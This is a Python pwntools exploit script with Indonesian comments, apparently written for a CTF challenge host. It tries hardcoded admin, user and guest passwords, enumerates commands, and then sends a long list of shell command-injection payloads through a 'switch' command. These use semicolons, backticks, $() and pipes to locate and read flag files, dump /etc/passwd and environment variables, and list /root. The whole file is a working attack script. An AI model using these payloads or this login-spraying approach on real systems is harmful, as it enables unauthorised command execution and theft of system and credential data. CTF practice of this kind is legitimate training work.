#!/usr/bin/env python3
from pwn import *
import re
import time

# ================= KONFIGURASI =================
HOST = "target-tim-lintasan-waktu.ctf"   # Ganti IP target
PORT = 8084

ACCOUNTS = [
    ("admin", "aDm1n_S3cr3t!"),
    ("user1", "Us3r1_P@ss"),
    ("guest", "guest"),
]

# Payload injection yang lebih agresif
PAYLOADS = [
    # Basic
    "x; cat /flag.txt; #",
    "x; cat /flag*; #",
    "x; cat /home/*/flag*; #",
    "x; cat /root/flag*; #",
    "x; cat /home/admin/*; #",

    # Find flag
    "x; find / -name '*flag*' 2>/dev/null | head -20; #",
    "x; find / -type f -name 'flag*' 2>/dev/null; #",
    "x; grep -r 'FLAG{' /home /root /var 2>/dev/null | head -10; #",

    # Privilege & info
    "x; id; whoami; #",
    "x; cat /etc/passwd; #",
    "x; ls -la /home; #",
    "x; ls -la /root; #",
    "x; env; #",

    # Chain lebih gila
    "x; cat /flag.txt || cat /home/admin/flag.txt || cat /root/flag.txt; #",
    "x; cat `find / -name flag.txt 2>/dev/null | head -1`; #",
    "x; python3 -c 'print(open(\"/flag.txt\").read())'; #",
    "x; python -c 'print(open(\"/flag.txt\").read())'; #",

    # Shell style
    "x; bash -c 'cat /flag.txt'; #",
    "x; sh -c 'cat /flag*'; #",
    "x$(cat /flag.txt)",
    "`cat /flag.txt`",
    "x|cat /flag.txt",
]

ENUM_CMDS = [
    "help", "users", "whoami", "status", "history",
    "ls", "id", "pwd", "env", "cat flag.txt",
    "cat /flag.txt", "cat flag", "flag"
]

context.log_level = "info"
# ==============================================

def get_flag(text):
    patterns = [
        r"FLAG\{[^}\n]{5,}\}",
        r"flag\{[^}\n]{5,}\}",
        r"CTF\{[^}\n]{5,}\}",
        r"[A-Za-z0-9_]{20,40}",
    ]
    for p in patterns:
        m = re.search(p, text)
        if m:
            return m.group(0)
    return None

def safe_recv(r, timeout=2):
    try:
        return r.recvuntil(b"> ", timeout=timeout).decode(errors="ignore")
    except:
        try:
            return r.recvall(timeout=1).decode(errors="ignore")
        except:
            return ""

def login(r, user, pwd):
    try:
        r.recvuntil(b"Username: ", timeout=3)
        r.sendline(user.encode())
        r.recvuntil(b"Password: ", timeout=3)
        r.sendline(pwd.encode())
        data = r.recvuntil([b"> ", b"Username:", b"Invalid", b"Wrong", b"failed"], timeout=3)
        if b"> " in data:
            log.success(f"Login OK → {user}")
            return True
        return False
    except:
        return False

def reconnect_and_login(user, pwd):
    r = remote(HOST, PORT)
    if login(r, user, pwd):
        return r
    r.close()
    return None

def exploit():
    r = None
    current_user = None
    current_pwd = None

    # === 1. Login agresif ===
    for user, pwd in ACCOUNTS:
        r = remote(HOST, PORT)
        if login(r, user, pwd):
            current_user = user
            current_pwd = pwd
            break
        r.close()
        time.sleep(0.3)

    if not r:
        log.error("Gagal login semua akun")
        return

    # === 2. Enumerasi cepat ===
    log.info("=== Enumerasi Command ===")
    for cmd in ENUM_CMDS:
        r.sendline(cmd.encode())
        resp = safe_recv(r)
        flag = get_flag(resp)
        if flag:
            log.success(f"[FLAG] dari '{cmd}': {flag}")
            print(resp)
            r.close()
            return
        if len(resp) > 20:
            print(f"[{cmd}] → {resp[:200].strip()}...")

    # === 3. Command Injection agresif ===
    log.info("=== Mulai Command Injection ===")
    for i, payload in enumerate(PAYLOADS, 1):
        log.info(f"[{i}/{len(PAYLOADS)}] Payload: {payload}")

        try:
            r.sendline(f"switch {payload}".encode())
            resp = safe_recv(r, timeout=2.5)
            print(resp[:600])

            flag = get_flag(resp)
            if flag:
                log.success(f"FLAG DITEMUKAN!\n{flag}")
                r.close()
                return

        except Exception as e:
            log.warning(f"Connection error: {e}")
            r.close()
            r = reconnect_and_login(current_user, current_pwd)
            if not r:
                log.error("Gagal reconnect")
                return
            time.sleep(0.5)

    # === 4. Last resort: coba baca file langsung via command lain ===
    log.info("=== Last resort: baca file langsung ===")
    last_cmds = [
        "cat /flag.txt",
        "cat flag.txt",
        "cat /home/admin/flag.txt",
        "cat /root/flag.txt",
        "head /flag*",
    ]
    for cmd in last_cmds:
        r.sendline(cmd.encode())
        resp = safe_recv(r)
        flag = get_flag(resp)
        if flag:
            log.success(f"FLAG DITEMUKAN dari '{cmd}': {flag}")
            print(resp)
            r.close()
            return

    log.failure("Flag belum ketemu. Coba sesuaikan payload atau cek lokasi flag di server.")
    r.close()

if __name__ == "__main__":
    exploit()
